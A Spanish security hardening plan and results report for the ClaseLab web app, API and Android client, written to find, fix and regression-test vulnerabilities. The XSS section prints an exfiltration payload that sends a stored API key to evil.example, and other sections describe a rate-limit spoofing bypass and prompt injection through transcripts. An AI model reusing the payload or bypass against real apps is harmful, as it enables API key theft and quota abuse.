# Plan: Endurecimiento de seguridad de ClaseLab

**Fecha:** 2026-12-07
**Estado:** IMPLEMENTADO (ver seccion de resultados al final)
**Alcance:** PWA web, API (Vercel serverless) y cliente Android
**Prioridad acordada:** seguridad primero (XSS, autenticación API, rate limit), luego corrección de bugs y rendimiento

---

## Objetivo

Cerrar los tres vectores de seguridad verificados en ClaseLab y, en la misma pasada, corregir los bugs que hacen que una transición falle de forma silenciosa. El repo funciona (55 tests verdes, CI verde en main) pero tiene un XSS almacenado explotable, endpoints pagos sin autenticación y un rate limit evadible.

## Contexto: hallazgos verificados

Todos los hallazgos siguientes se reprodujeron ejecutando el código real del repo, no por lectura.

### S1 - XSS almacenado que roba la clave de API (CRÍTICO)

La función esc() (app.js:35) convierte el apóstrofo en su entidad HTML. Pero el tokenizer HTML decodifica las entidades dentro del valor del atributo antes de compilar el handler inline, así que el apóstrofo vuelve a existir y rompe la cadena JS.

Sinks confirmados:

| Ubicación | Dato interpolado | Origen |
|---|---|---|
| app.js:697 | c.key = 'm:' + r.materia | materia de un backup importado (.json externo), texto libre |
| study-plan.js:193 | h.materia | Editable por el usuario en la vista Horario, persistido en localStorage |
| study-plan.js:102,122-125 (latente) | subject.id | studyState() valida solo typeof s.id === 'string', sin charset |

Exploit reproducido end-to-end con Chromium y un origen HTTP real:

    Entrada: backup con "materia": "x');fetch('https://evil.example/?k='+localStorage.claselab_key);//"

    HTML generado:
      onclick="setFiltro('m:x&#39;);fetch(&#39;https://evil.example/?k=&#39;+localStorage.claselab_key;//')"

    Atributo tras decodificar entidades:
      setFiltro('m:x');fetch('https://evil.example/?k='+localStorage.claselab_key;//')

    Resultado: window.__exfil = https://evil.example/?k=gsk_MI_CLAVE_SECRETA

La clave de Groq vive en localStorage en texto claro (app.js:1905), así que el backup manipulado la exfiltra. El replace de apóstrofos de app.js:697 es código muerto: esc() ya había convertido las comillas simples, así que nunca encuentra nada. El autor creía tener una protección que no existe.

La CSP no mitiga nada: script-src-attr 'unsafe-inline' (vercel.json:9) sanciona precisamente los handlers inline.

### S2 - Endpoints pagos sin autenticación (ALTO)

api/estudiar.js:149 y api/transcribe.js:33 resuelven la clave con esta cadena:

    const key = boundedText(process.env.GROQ_API_KEY || req.headers['x-groq-key'], 500);

Verificado con los handlers reales:

| Despliegue | Comportamiento |
|---|---|
| GROQ_API_KEY configurado | Gana la clave del servidor. Probe: Authorization: Bearer SERVER_KEY aunque el cliente envíe x-groq-key: CLIENT_KEY. Todo visitante anónimo gasta la cuota del dueño. |
| Sin variable de entorno | Se usa la cabecera del llamante verbatim como Bearer, el endpoint es un proxy abierto de Groq. |
| Ninguna | Devuelve 500 (no 401) instruyendo al llamante anónimo que supply una clave. |

Consecuencia adicional: la clave que el usuario guarda en Ajustes se ignora silenciosamente en producción (app.js:1905 la guarda, la UI dice "Clave guardada", pero el operador paga).

Además, /api/transcribe desactiva el body parser (api/transcribe.js:6) y no valida Origin ni configura CORS: una página de otro origen puede hacer POST con Content-Type: text/plain (CORS-safelisted, sin preflight) y quemar la cuota sin leer la respuesta. /api/estudiar no es explotable así (su body debe ser JSON, lo que fuerza preflight).

### S3 - Rate limit evadible y no distribuido (ALTO)

api/http-guard.mjs:1 usa un Map a nivel de módulo: en Vercel cada instancia warm (y cada región) tiene su propio contador, así que el límite efectivo es 12 por N_instancias por minuto.

La clave se deriva de x-forwarded-for, luego x-real-ip, luego socket.remoteAddress (http-guard.mjs:26-30), y normalizeIp acepta cualquier cadena de 2-64 caracteres del conjunto [0-9a-f:.] (p.ej. deadbeef0), tomando el primer elemento de la lista (la convención de proxy es añadir la IP real al final).

Verificado con api/http-guard.mjs real:

    20 requests con la misma IP   -> 8 bloqueados (el umbral de 12 funciona)
    20 requests rotando la IP     -> 0 bloqueados (bypass total)

Matiz de producción (verificado, no asumido): Vercel reescribe x-forwarded-for con la IP real del cliente, así que la rotación no funciona en Vercel estándar; sí funciona en vercel dev, detrás de cualquier proxy que añada XFF, y en cualquier despliegue autoalojado. Vercel publica x-vercel-forwarded-for precisamente porque x-forwarded-for puede ser sobreescrito si usas un proxy encima de Vercel, y el código nunca lo lee.

Falsos positivos para usuarios legítimos: 12/min por IP y el cliente hace un request por segmento de audio (app.js:1157), con segmentos de hasta 10 minutos, 6 requests por clase de 1 hora y 12 para una clase de 2 horas (justo el presupuesto, el siguiente da 429). CGNAT móvil y oficinas comparten IP, 429 colaterales.

### C - Bugs de corrección que hacen fallar en silencio (MEDIO-ALTO)

| # | Hallazgo | Ubicación |
|---|---|---|
| C1 | renderDetalle hace await dbGet y luego escribe el DOM: con dos abrirClase seguidos, el DOM puede mostrar la clase A mientras claseAbiertaId es B, se transcribe B mirando A | app.js:797-824 |
| C2 | generarEstudio no tiene finally: si renderLista() o renderDetalle() rechazan, la promesa rechaza sin observarse y el toast nunca aparece | app.js:1239-1247 |
| C3 | Una transcripción fallida deja estado 'transcribiendo' persistido para siempre; solo un reintento exitoso lo restaura | app.js:1169-1172 |
| C4 | studyState() escribe en localStorage en cada lectura (studySave incondicional en L46). Medido: 1002 escrituras + 1002 lecturas en un solo renderPlan() con 50 registros | study-plan.js:37-48 |
| C5 | renderLista hace dbAll() dos veces; cada dbAll() es un getAll() que trae los Blobs de audio de todas las clases | app.js:710,719 |
| C6 | openDB sin onblocked ni db.onversionchange: con otra pestaña abierta la promesa nunca resuelve y la app queda colgada sin toast | app.js:302-311 |
| C7 | getBitrate() devuelve NaN con un valor corrupto, segmentMsPara(NaN) es NaN y los segmentos nunca rotan: la grabación crece sin límite | app.js:241,246-250,447 |
| C8 | dbPut/dbDel resuelven en req.onsuccess, no en tx.oncomplete: si la transacción aborta después, la promesa resuelve igual y el llamador cree que escribió | app.js:337-351 |
| C9 | getAll() del store completo en cada interacción, incluyendo los Blobs de audio | app.js:314 |

### A - API: corrección y coste (ALTO)

| # | Hallazgo | Ubicación | Verificación |
|---|---|---|---|
| A1 | El path de generación no hace lotes: une los fragmentos con un separador y los manda en una sola llamada. Con 500k chars son ~125k tokens contra una ventana de contexto de 131,072 tokens, siempre falla por exceso de contexto | api/estudiar.js:96-116 | prompt real medido: 500.160 chars en 1 request |
| A2 | La rama 413 (fragments.length > 8) es código muerto: 500.000 chars / 80.000 = 7 fragmentos, nunca > 8 | api/estudiar.js:98-103 | splitTranscript real |
| A3 | modo 'condensar' con más de 320k chars devuelve 500 en vez de 413 (condensarPorLotes lanza un Error sin .status) | api/study-contract.mjs:178 | medido: status 500 con mensaje "supera el maximo de 4" |
| A4 | El handler normaliza antes de validar: validarEstudio nunca ve el payload crudo, así que una pregunta con correcta: 99 se descarta en silencio y se responde 200 con 1 pregunta de 2 | api/estudiar.js:118-125 | medido: status 200, 1 pregunta servida |
| A5 | batchesTotal cuenta fragmentos, no llamadas upstream, telemetría engañosa | api/estudiar.js:172 | - |
| A6 | Sin timeout (AbortSignal) ni retry: un upstream colgado consume los 120s/60s completos | api/estudiar.js:47-56, api/transcribe.js:48-52 | - |
| A7 | Texto del proveedor reenviado al cliente verbatim (puede echoing fragments de clave); el status de Groq se copia al endpoint, un 429 upstream se reporta como 502 | api/estudiar.js:59-62,181, api/transcribe.js:55-56 | - |
| A8 | Sin delimitación de la transcripción: un separador forjado por la transcripción, o un "ignora lo anterior" en el contenido, dirige el modelo | api/estudiar.js:107,167-171 | - |

### T - Toolchain, CI y Android (MEDIO)

- android.yml no corre en pull_request, los cambios de Android nunca se validan antes de merge (android.yml:3-6).
- La clave real de Gemini se compila en el APK: android.yml:52 escribe GEMINI_API_KEY en .env, el plugin secrets la inyecta en BuildConfig, GeminiAiService.kt:78 la lee, queda en el artefacto subido con 30 días de retención. La app ya permite clave propia en runtime (SettingsScreen.kt:193), así que la clave embebida es innecesaria.
- Sin permissions: en ningún workflow; secrets interpolados directo en run:, un valor con $(...) lo ejecuta el shell.
- package.json sin "type": "module" (los .js de api/ son ESM), warning MODULE_TYPELESS_PACKAGE_JSON en cada ejecución.
- check:js no cubre api/study-contract.mjs ni api/http-guard.mjs.
- Sin lockfile y vercel "^59.16.0" flotante, instalaciones no reproducibles y sin npm audit.
- Sin ESLint/Prettier/.editorconfig/.nvmrc; node-version: 22 flota dentro de 22.x.
- vercel.json sin HSTS, nosniff, Referrer-Policy ni Permissions-Policy.
- CSP solo en vercel.json: index.html no tiene meta http-equiv Content-Security-Policy, así que fuera de Vercel (GitHub Pages, Netlify, python -m http.server, el WebView de Android) la app se sirve sin CSP.
- .gitignore no cubre .env.*, *.jks, *.p12, *.pem.
- El service worker cachea toda respuesta same-origin sin allowlist, el caches.put no está dentro de e.waitUntil() (falla en silencio) y no tiene .catch() (cuota agotada, unhandled rejection).
- Sin wrapper de Gradle en el repo, el build de Android no es reproducible (el CI instala Gradle 9.3.1 a mano, que sí coincide con AGP 9.1.1).

## Enfoque y decisiones

**Ruta elegida: corregir el origen, no los síntomas.** Se ataca la clase de bug (interpolación en handlers inline) y no solo los dos sinks concretos, porque el repo ya sufrió esto antes: el diseño del 2026-09-24 lista "El HTML generado con el ID de una clase interpolado en atributos onclick permite XSS almacenado" como problema #1, y el arreglo fue parchear app.js con data-id + delegación. study-plan.js quedó con el patrón viejo.

**Migrar los handlers inline a data-* + delegación** en vez de intentar escapar mejor. Es el patrón que la lista de clases ya usa bien (app.js:1931-1932), elimina la clase entera, y habilita script-src-attr 'none' como segunda barrera. El coste es tocar 122 handlers (79 en index.html, 10 en app.js, 33 en study-plan.js); el beneficio es que la CSP deja de ser decorativa.

**Para la API, dos rutas de credencial explícitas** en vez de una con fallback silencioso:
- x-groq-key presente: se usa la clave del llamante (modelo BYOK, el que ya usa el cliente).
- Ausencia de x-groq-key y GROQ_API_KEY del servidor: se usa la del servidor solo tras autenticar, nunca en abierto.

**Rate limit: IP de plataforma confiada** (x-vercel-forwarded-for / x-real-ip, tomando el último elemento de XFF) y un presupuesto distribuido documentado, con el limitador en memoria degradándose a best-effort de forma explícita.

**El cliente deja de depender de GROQ_API_KEY del servidor para funcionar**: hoy la clave que el usuario guarda en Ajustes se ignora en producción. El arreglo es que la clave propia del usuario se respete siempre, y el modo servidor (cuota del operador) sea explícito.

## Alcance

**Dentro:**
- app.js, study-plan.js, index.html, sw.js, styles.css
- api/estudiar.js, api/transcribe.js, api/http-guard.mjs, api/study-contract.mjs
- vercel.json, package.json, .gitignore, .github/workflows/web.yml, .github/workflows/android.yml
- app/build.gradle.kts, app/src/main/java/com/example/claselab/data/ai/GeminiAiService.kt
- Suites nuevas en tests/ y test/

**Fuera (deliberado):**
- Rediseño visual o de flujos de usuario
- Funcionalidad nueva (el PR #4 revertido no se retoma aquí)
- El cliente Android más allá de seguridad, CI y reproducibilidad del build
- Migrar app.js a módulos ES: es la deuda más grande pero no bloquea nada de este plan

## Tareas

### Fase 1 - Seguridad (bloqueante, máxima prioridad)

#### T1.1 - Migrar handlers inline a delegación con data-*

Cierra S1 de raíz y elimina la clase de bug.

- **Archivos:** index.html, app.js, study-plan.js, styles.css (sin cambios de estilo), tests/web-security.test.cjs
- **Qué:** los 122 handlers inline pasan a atributos data-accion + data-arg. Un único listener delegado por contenedor (patrón ya presente en app.js:1931-1932) despacha a las funciones existentes.
- **Restricciones:**
  - El HTML estático de index.html conserva onclick solo con literales constantes hasta que el listener esté en su sitio; la migración se hace archivo por archivo, no de golpe.
  - Ningún dato controlable por el usuario aparece dentro de un atributo de handler. La regla es: data-* si el valor es texto, Number si es índice.
  - Los data-* se escapan con esc(); los valores numéricos se validan con Number.isInteger antes de interpolarlos.
- **Verificación:**
  - Test nuevo: "ningún handler inline contiene un valor interpolado controlable por el usuario" (falla hoy en app.js:697, study-plan.js:193).
  - Test nuevo: "ningún data-* contiene texto sin escapar".
  - Regresión: los 55 tests existentes siguen verdes.

#### T1.2 - Endurecer la CSP

- **Archivos:** vercel.json, index.html
- **Qué:** script-src-attr 'none' en cuanto T1.1 esté completo. Añadir object-src 'none', base-uri 'none', form-action 'self'.
- **Además:** copiar la política como meta http-equiv Content-Security-Policy en index.html para que exista CSP fuera de Vercel. Nota: la meta tag no puede usar el sha256 del script inline, así que ese script se mueve a un .js externo y el hash sobra.
- **Verificación:** test de integridad que recalcule el hash del script inline y compare con vercel.json (hoy nadie lo comprueba: editarlo rompe el tema en silencio).

#### T1.3 - Autenticación y rutas de credencial explícitas en la API

Cierra S2.

- **Archivos:** api/estudiar.js, api/transcribe.js, api/http-guard.mjs, app.js (Ajustes)
- **Qué:**
  - x-groq-key presente: se usa esa clave (BYOK). Se respeta siempre, sin que la variable de entorno la pise.
  - x-groq-key ausente: si el servidor tiene GROQ_API_KEY, se exige un token de app (CLASELAB_APP_TOKEN) que el cliente envía en x-app-token; sin él, 401.
  - Sin ninguna de las dos: 401 con mensaje accionable (hoy es 500).
  - Si CLASELAB_APP_TOKEN no está configurado, el modo servidor queda deshabilitado por completo: no hay ruta anónima a la cuota del operador.
  - Validación de Origin en ambos endpoints: rechazar orígenes distintos del propio.
- **Restricciones:** los tests no llaman a IA ni consumen credenciales; se comprueba el Authorization resultante con un fetch stub.
- **Verificación:** test "con GROQ_API_KEY configurado y sin token, la petición se rechaza con 401"; test "con x-groq-key, el Bearer es la clave del cliente aunque exista variable de entorno".

#### T1.4 - Rate limit con IP confiada y presupuesto por ruta

Cierra S3.

- **Archivos:** api/http-guard.mjs, tests de API
- **Qué:**
  - Prioridad de IP: x-vercel-forwarded-for, luego x-real-ip, luego último elemento de x-forwarded-for, luego socket.remoteAddress.
  - normalizeIp valida IPv4/IPv6 reales, no cadenas hexadecimales arbitrarias.
  - Dos presupuestos independientes: ruta BYOK (más generosa, porque el costo es del usuario) y ruta servidor (más estricta, porque el costo es del operador).
  - Contar llamadas upstream, no requests HTTP (hoy un request de generación puede costar 2 llamadas por el reintento de JSON).
  - El límite por IP se sube para el camino de transcripción, que hace un request por segmento de audio.
- **Documentación:** README.md deja de llamar al rate limit "best-effort" sin matiz y explica el límite real y la necesidad de un WAF/KV para un límite global.
- **Verificación:** test "el request 13 en la ventana se rechaza"; test "rotar la IP de origen no crea cubetas nuevas (usando la cabecera de plataforma)"; test "las dos rutas tienen presupuestos independientes".

#### T1.5 - Redactar errores del proveedor y mapear estados

- **Archivos:** api/estudiar.js, api/transcribe.js
- **Qué:** no reenviar el texto del proveedor; loguear en servidor con un id de correlación y devolver un mensaje propio. Mapa explícito: upstream 429 a 429, upstream 400 a 502 con texto propio, upstream 5xx a 502, clave ausente a 401, 405 con cabecera Allow: POST.

#### T1.6 - Timeout y límites de coste

- **Archivos:** api/estudiar.js, api/transcribe.js
- **Qué:** AbortSignal.timeout() en las llamadas al proveedor, con presupuesto de tiempo total por request. max_tokens acotado según el lote.

#### T1.7 - La clave no se expone a la exfiltración

- **Archivos:** app.js, docs, .env.web.example
- **Qué:** documentar que la clave vive en localStorage del dispositivo y que está expuesta a cualquier XSS (por eso T1.1 es bloqueante). La clave propia del usuario debe seguir funcionando cuando el servidor tiene clave (arregla el bug C11 del informe).

### Fase 2 - Corrección de la API

#### T2.1 - Batching real o límite coherente (A1, A2, A5)

- **Archivos:** api/estudiar.js, api/study-contract.mjs
- **Qué:** el path de generación hace lotes de verdad (una llamada por fragmento y fusión posterior) o se baja MAX_TRANSCRIPT_CHARS a un valor que cabe en la ventana de contexto del modelo (400k chars, ~100k tokens) y se elimina la rama 413 muerta. La opción preferida combina ambas: batching con el límite como red de seguridad. batchesTotal pasa a contar llamadas upstream reales.
- **Verificación:** test "un transcript de 500k chars produce N llamadas upstream, cada una dentro del presupuesto de tokens".

#### T2.2 - Validar antes de normalizar (A4)

- **Archivos:** api/estudiar.js
- **Qué:** validarEstudio(rawStudy) sobre el payload crudo, y después normalizarEstudio. Hoy el orden invertido hace que las ramas estrictas nunca se ejecuten y una pregunta corrupta se pierda en silencio.
- **Verificación:** test "un quiz con correcta: 99 produce 502, no 200 con la pregunta descartada".

#### T2.3 - 413 coherente en modo condensar (A3)

- **Archivos:** api/study-contract.mjs, api/estudiar.js
- **Qué:** el error de exceso de lotes lleva status = 413 (hoy es 500).

#### T2.4 - Delimitar la transcripción en el prompt (A8)

- **Archivos:** api/estudiar.js, api/transcribe.js
- **Qué:** el contenido del usuario se marca como dato no confiable con un delimitador explícito, y x-audio-prompt se acota.

### Fase 3 - Corrección del cliente

#### T3.1 - Race de renderDetalle (C1)

- **Archivo:** app.js
- **Qué:** token de secuencia: abrirClase incrementa un contador, renderDetalle descarta el render si el token ya cambió.

#### T3.2 - generarEstudio con finally (C2)

- **Archivo:** app.js
- **Qué:** mover el limpiado de la UI al finally, como ya hace transcribirClase.

#### T3.3 - Estado transcribiendo no se queda colgado (C3)

- **Archivo:** app.js
- **Qué:** en el catch, restaurar el estado previo (transcrita/grabada) o un estado error explícito.

#### T3.4 - openDB robusto (C6, C7)

- **Archivo:** app.js
- **Qué:** onblocked con mensaje al usuario, db.onversionchange que cierra el handle, e init() que no continúe si la DB falló.

#### T3.5 - dbPut/dbDel resuelven al confirmar (C8)

- **Archivo:** app.js
- **Qué:** esperar tx.oncomplete / tx.onabort.

#### T3.6 - Bitrate corrupto (C7)

- **Archivo:** app.js
- **Qué:** getBitrate() valida rango y devuelve un valor por defecto ante NaN.

### Fase 4 - Rendimiento

#### T4.1 - studyState() puro (C4)

- **Archivo:** study-plan.js
- **Qué:** cachear el estado parseado en una variable de módulo e invalidarlo al escribir. studyState() deja de escribir en cada lectura. Impacto: de unas 1000 escrituras a menos de 10 por render.
- **Verificación:** test de regresión "un renderPlan escribe a localStorage como máximo N veces".

#### T4.2 - renderLista lee la base una vez y sin audio (C5, C9)

- **Archivos:** app.js
- **Qué:** eliminar el segundo dbAll(), cachear la lista en memoria, y evitar traer los Blobs de audio cuando solo se necesita la lista.

#### T4.3 - Debounce en la búsqueda y en el filtro

- **Archivos:** index.html, app.js
- **Qué:** debounce de unos 200 ms en el input de búsqueda de clases y en la búsqueda de texto; en la transcripción, resaltar solo la ventana visible en vez de reconstruir el HTML completo (las transcripciones admiten hasta 2.000.000 de caracteres).

### Fase 5 - Android: CI, secretos y reproducibilidad

#### T5.1 - La clave de Gemini no viaja en el APK

- **Archivos:** .github/workflows/android.yml, app/build.gradle.kts, app/src/main/java/com/example/claselab/data/ai/GeminiAiService.kt
- **Qué:** el build de CI compila con un placeholder, no con la clave real. La app ya pide la clave propia en Ajustes (SettingsScreen.kt:193), así que la funcionalidad no depende de la clave embebida.

#### T5.2 - android.yml valida en pull_request

- **Archivo:** .github/workflows/android.yml
- **Qué:** añadir pull_request al trigger, permissions: contents: read, y pasar los secrets por env: en vez de interpolarlos en run:.

#### T5.3 - Gradle wrapper

- **Archivos:** gradle/wrapper/gradle-wrapper.properties, gradlew, gradlew.bat
- **Qué:** commitear el wrapper para que el build sea reproducible y no dependa de la versión de Gradle que el CI instala a mano.

### Fase 6 - Toolchain, CSP e integridad de configuración

#### T6.1 - package.json y lockfile

- **Archivos:** package.json, package-lock.json
- **Qué:** "type": "module" o renombrar los .js de api/ a .mjs; check:js cubriendo también api/study-contract.mjs y api/http-guard.mjs; vercel con versión fijada; lockfile commiteado.

#### T6.2 - Lint, formato y pinning

- **Archivos:** eslint.config.js, .prettierrc, .editorconfig, .nvmrc
- **Qué:** tooling mínimo y pinning de la versión de Node en CI.

#### T6.3 - Cabeceras de seguridad en vercel.json

- **Archivo:** vercel.json
- **Qué:** Strict-Transport-Security, X-Content-Type-Options: nosniff, Referrer-Policy, Permissions-Policy.

#### T6.4 - .gitignore completo

- **Archivo:** .gitignore
- **Qué:** .env.*, *.jks, *.p12, *.pem, *.key, google-services.json, *.tsbuildinfo. Revisar la re-inclusión de debug.keystore.

#### T6.5 - Service worker con allowlist

- **Archivo:** sw.js
- **Qué:** cachear solo un conjunto declarado de assets (no toda respuesta same-origin), meter el caches.put dentro de e.waitUntil() y añadir catch().

### Fase 7 - Cobertura de pruebas

#### T7.1 - Tests que cierran los hallazgos

- **Archivos:** tests/, test/
- **Qué:** tests que fallen hoy y pasen después:
  - Handler de /api/transcribe (hoy importado y nunca invocado: tests/api-contract.test.mjs:15).
  - Precedencia de clave (env vs cabecera).
  - Modo condensar y su 413.
  - El 413 de la rama muerta de generación.
  - Mapeo de estados del proveedor.
  - Rate limit: umbral, spoofing de IP, presupuestos por ruta.
  - Escapado en contexto de handler inline (el que hoy no detecta nada).
  - md2html con script y onerror en las notas.
  - sw.js: bypass de /api/, fallback de navegación, limpieza en activate.
  - Integridad de vercel.json: hash de la CSP, cabeceras presentes.
  - study-plan.js: studyState, guideForSubject, subjectId, buildStudyPackage, validateStudyPackage (hoy unas 40 de sus 57 funciones sin test).
  - .gitignore: cobertura de .env* y keystores.

## Orden de ejecución

    Fase 1 (seguridad)  ->  Fase 2 (API)  ->  Fase 3 (corrección cliente)
                                            ->  Fase 4 (rendimiento)
                                            ->  Fase 5 (Android)  ->  Fase 6 (toolchain)  ->  Fase 7 (tests)

Las Fases 1-3 van en un solo PR: son el núcleo de seguridad y corrección, y sin ellas las demás son cosméticas. La Fase 4 va en un segundo PR (es independiente y toca las mismas funciones). Las Fases 5-7 van en un tercero.

## Cómo verificar

**Local (sin red, sin credenciales):**

    npm test          # 55 tests existentes + las nuevas
    npm run check     # incluye node --check sobre todos los .js/.mjs

**Exploit de regresión:** los tests T1.1, T1.3 y T1.4 deben fallar contra el código actual. Antes de tocar producción, se confirma que fallan y que pasan después. El exploit de S1 está reproducido en Chromium con un origen HTTP real y debe quedar como test de regresión.

**Manual en navegador (obligatorio, la suite estática no basta):**
- Importar un backup con materia maliciosa y verificar que no se ejecuta nada.
- Editar la materia del horario y comprobar que el botón Grabar no inyecta.
- Verificar que la CSP con script-src-attr 'none' no rompe ningún botón.
- Transcribir una clase larga (más de 40k chars) y confirmar el flujo de condensado.
- Grabar, pausar y reanudar para validar la rotación de segmentos.

**CI:** Web CI y Android CI verdes en el PR, con Android CI corriéndose ahora también en pull_request.

## Riesgos y mitigaciones

| Riesgo | Mitigación |
|---|---|
| T1.1 rompe botones al migrar 122 handlers | Migrar archivo por archivo, un listener delegado por contenedor, y la suite existente como red de seguridad; el lint de handlers inline (tests/static-integrity.test.cjs) obliga a registrar cada suite nueva |
| T1.3 rompe el flujo de IA si la app no envía el token nuevo | El camino BYOK no cambia para el usuario final; el token solo aplica al modo servidor. Un 401 nuevo lleva un mensaje que explica cómo configurarlo |
| T1.4 mete a usuarios legítimos en 429 | Presupuestos separados por ruta y límite por IP más alto en transcripción, que hace un request por segmento |
| T2.1 (batching real) cambia la calidad del material | Batching por fragmento con fusión posterior puede perder preguntas; por eso la opción preferida combina el límite de seguridad con el batching, y se valida con una transcripción real de 500k chars antes de cerrar |
| T3.1 (token de secuencia) deja alguna vista sin renderizar | El token solo descarta renders obsoletos; el render vigente siempre pasa |
| Cambiar MAX_TRANSCRIPT_CHARS rompe transcripciones que antes funcionaban | Hoy las de 500k chars ya fallan por contexto (A1), así que el límite solo hace explícito un fallo preexistente |

## Fuera de alcance de esta entrega

- Migrar app.js (1.965 líneas, 136 funciones, unas 195 variables globales) a módulos ES con un bundler. Es la deuda estructural más grande, pero no es necesaria para cerrar los hallazgos de seguridad y sería un PR de otro orden de magnitud.
- La deuda de duplicación de CSS (30 selectores repetidos en styles.css, 7 en study-plan.css, 4 definidos en ambos) y de las unas 195 variables globales de window.
- La unificación de las tres regex distintas de validación de IDs (app.js:80, app.js:319, study-core.js:157).
- Retomar la funcionalidad del PR #4 revertido (tutor oral y Consejo de tutores).
- El cliente Android más allá de seguridad, CI y reproducibilidad.

## Nota sobre el estado actual

Este plan se escribió sin modificar el repositorio. El trabajo exploratorio se hizo sobre una copia en /workspace/clase-ia descargada vía la integración de GitHub, y todas las verificaciones se ejecutaron con el código real del repo: node --test, los handlers con fetch stub, y Chromium headless con un origen HTTP real.

---

## Resultados de la implementacion (2026-12-07)

Todas las fases se implementaron y verificaron. `npm run check` pasa completo:
**107 tests, 0 fallos, 0 errores de lint.**

### Lo que quedo cerrado

| # | Hallazgo | Como se cerro | Verificacion |
|---|---|---|---|
| S1 | XSS almacenado | Los 122 manejadores inline migraron a `data-accion` + delegacion con lista blanca. El dato viaja como atributo escapado y se lee con `JSON.parse`, nunca como codigo. | Exploit reproducido en Chromium: la carga maliciosa viaja como dato y **no se ejecuta**. Suite `tests/inline-handler-security.test.cjs`. |
| S2 | Cuota del operador expuesta | Dos rutas explicitas en `server/credenciales.mjs`: BYOK (`x-groq-key`) o cuota del servidor **solo** con `x-app-token`. Sin token, `401`. | `tests/api-credentials.test.mjs` (6 tests) + verificacion con los handlers reales. |
| S3 | Rate limit evadible | IP de plataforma confiada (`x-vercel-forwarded-for`, `x-real-ip`, ultimo elemento de XFF); un XFF de un solo elemento se descarta. Presupuestos por ruta y conteo de llamadas al modelo aparte. | `tests/api-hardening.test.mjs`: rotar la IP ya no evade. |
| A1 | Contexto excedido | Batching real: una llamada por fragmento, fusion posterior. | Test con 400k chars: varias llamadas, cada una dentro del presupuesto. |
| A4 | Material corrupto en silencio | Se valida el payload **crudo** antes de normalizar. | Un quiz con `correcta: 99` ahora da `502`, no `200` con material incompleto. |
| A3 | 500 vs 413 | El error de exceso de lotes lleva `status = 413`. | Verificado: `413`. |
| C1 | Render de clase equivocada | Token de secuencia en `renderDetalle`/`abrirClase`. | `tests/client-correctness.test.cjs`. |
| C2 | Estado de error que escapa | `finally` en `generarEstudio`. | Suite de correccion del cliente. |
| C3 | `transcribiendo` colgado | El `catch` restaura `transcrita`/`grabada`. | Suite de correccion del cliente. |
| C8 | Escritura no confirmada | `dbPut`/`dbDel` resuelven en `tx.oncomplete`. | Suite de correccion del cliente. |
| C4 | 1000 escrituras por render | Estado del plan cacheado; `studyState()` solo persiste si la normalizacion cambio algo. | **De ~1000 a 0 escrituras** por render de 50 registros. |
| C7 | Bitrate corrupto | `getBitrate()` valida el rango; `segmentMsPara()` se protege. | Suite de correccion del cliente. |
| G11 | Clave de Gemini en el APK | El build de CI usa un marcador de posicion y verifica que la clave real no aparezca en el build. | Suite de service worker y config. |
| G10 | CI sin validar PRs | `android.yml` corre en `pull_request` y declara `permissions`. | Suite de service worker y config. |

### Hardening adicional

- CSP con `script-src-attr 'none'` (cabecera en `vercel.json` + meta tag en `index.html` para hosting fuera de Vercel).
- Cabeceras HSTS, nosniff, Referrer-Policy, Permissions-Policy, COOP.
- `inlineMd` escapa por si misma: el renderizador ya no depende de que el llamador haya escapado antes.
- Service worker con allowlist, `waitUntil` y `catch` en la escritura de cache.
- `api/package.json` y `server/package.json` con `type: module`: el aviso `MODULE_TYPELESS_PACKAGE_JSON` desaparece sin romper los tests CommonJS.
- ESLint, `.editorconfig`, `.nvmrc`, lockfile y Gradle wrapper (checksum verificado contra el oficial).
- Secrets por `env:` en los workflows, nunca interpolados en `run:`.

### Verificacion en navegador

Con Chromium headless y un origen HTTP real:

- Las 7 vistas navegan correctamente; un clic real en la nav inferior cambia de vista.
- La CSP no produce ninguna violacion ni error de consola.
- El exploit del backup malicioso no dispara ninguna peticion a `evil.example`.
- El flujo completo (crear clase, abrir detalle, las 4 pestañas, opciones de quiz, dashboard de estudio) funciona sin errores.

### Fuera de alcance, sin cambios

La migracion de `app.js` a modulos ES, la deduplicacion de CSS, la unificacion de las tres regex de IDs y el PR #4 revertido siguen fuera de alcance, tal como se documento en el plan.
### Despliegue en Vercel (verificado contra el preview desplegado)

Tres problemas del despliegue, encontrados probando el preview real y no solo el codigo:

- **Funciones serverless fantasma.** Vercel crea una funcion por cada archivo fuente de `api/`. Los modulos auxiliares ahi quedaban expuestos como `/api/credenciales`, `/api/errores`, `/api/http-guard` y `/api/study-contract`, respondiendo 500 y consumiendo funciones del despliegue. Movidos a `server/`, siguiendo la recomendacion de la documentacion de Vercel: "Keep shared utilities and route modules outside api/".
- **`Cache-Control` duplicado en el service worker.** El patron `/(.*).(js|css)` tambien matcheaba `/sw.js`, asi que recibia dos cabeceras `Cache-Control` (`no-cache` y `must-revalidate`). Vercel aplica los bloques en orden y gana el ultimo, con lo que el service worker acababa con `must-revalidate` en vez de `no-cache`. El patron nuevo `/:file((?!sw[.]js).*).(js|css)` lo excluye.
- **Los entrypoints compilados a CommonJS.** Al vaciar `api/` de auxiliares se perdio su `package.json`, y Vercel decide el tipo de modulo con el `package.json` mas cercano al archivo fuente: sin el, compila el ESM a CommonJS y la funcion falla con 500 `FUNCTION_INVOCATION_FAILED`. `api/package.json` vuelve a declarar `type: module`.

Comprobado en el preview desplegado:

- `/api/estudiar` y `/api/transcribe` responden 405 a GET y 401 a POST sin credencial.
- `/api/credenciales`, `/api/errores`, `/api/http-guard` y `/api/study-contract` responden 404.
- `/sw.js` recibe `no-cache, no-store, must-revalidate`; `/app.js`, `must-revalidate`; los iconos, `immutable`.
- La app carga sin errores de consola: 94 acciones delegadas, 0 handlers inline, service worker registrado.

Dos tests nuevos blindan esto: uno comprueba que `api/` solo contiene los entrypoints, y otro que ninguna ruta recibe la misma cabecera dos veces, usando el parser de rutas real de Vercel.
